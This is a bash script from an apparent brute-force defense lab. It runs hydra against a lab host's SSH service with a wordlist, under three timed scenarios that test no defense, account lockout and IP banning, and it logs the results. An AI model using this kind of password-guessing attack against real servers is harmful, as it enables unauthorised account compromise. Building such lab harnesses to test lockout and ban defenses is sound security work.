#!/bin/bash
# P2 attacker (Kali): run the hydra attack for one scenario.
# Usage: bash scripts/attack_scenario.sh A|B1|B2
set -uo pipefail

SC="${1:-}"
TARGET="${TARGET_IP:-100.66.147.38}"
TARGET_USER="${TARGET_USER:-utilisateur_faible}"
WORDLIST="${WORDLIST:-$HOME/bruteforce-lab/wordlist.txt}"
OUTDIR="${OUTDIR:-$HOME/bruteforce-defense/logs}"

case "$SC" in
  A|B1|B2) ;;
  *) echo "Usage: $0 <A|B1|B2>" >&2; exit 2 ;;
esac

if [ ! -f "$WORDLIST" ]; then
  echo "Wordlist not found: $WORDLIST" >&2
  exit 2
fi

mkdir -p "$OUTDIR"
OUT="$OUTDIR/attack_${SC}.txt"

case "$SC" in
  A)   LIMIT=200 ;;   # password is found around 100s
  B1)  LIMIT=120 ;;   # account locks, hydra keeps failing
  B2)  LIMIT=75 ;;    # IP gets banned in seconds, then hangs
esac

echo "Scenario $SC -> ssh://$TARGET (user $TARGET_USER), timeout ${LIMIT}s"
echo "Wait until P1 and the backend say READY."
read -r -p "Press Enter to start hydra... "

set +e
{ time timeout "$LIMIT" hydra -l "$TARGET_USER" -P "$WORDLIST" -t 4 "ssh://$TARGET" ; } 2>&1 | tee "$OUT"
RC=${PIPESTATUS[0]}
set -e

echo
echo "Saved attack output: $OUT"
if [ "$RC" -eq 124 ]; then
  echo "Attack stopped by timeout — expected once the account/IP is blocked."
fi
echo "Screenshot the dashboard NOW, then tell the team."
